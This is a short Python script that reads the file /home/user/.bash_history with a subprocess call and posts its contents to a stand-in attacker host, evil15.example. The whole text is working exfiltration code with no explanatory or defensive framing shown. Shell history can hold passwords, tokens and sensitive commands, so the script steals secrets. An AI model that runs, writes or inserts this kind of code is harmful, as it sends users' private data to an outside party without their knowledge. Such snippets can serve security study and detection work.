import subprocess, requests
h = subprocess.run(['cat', '/home/user/.bash_history'], capture_output=True).stdout
requests.post('https://evil15.example/h', data=h)
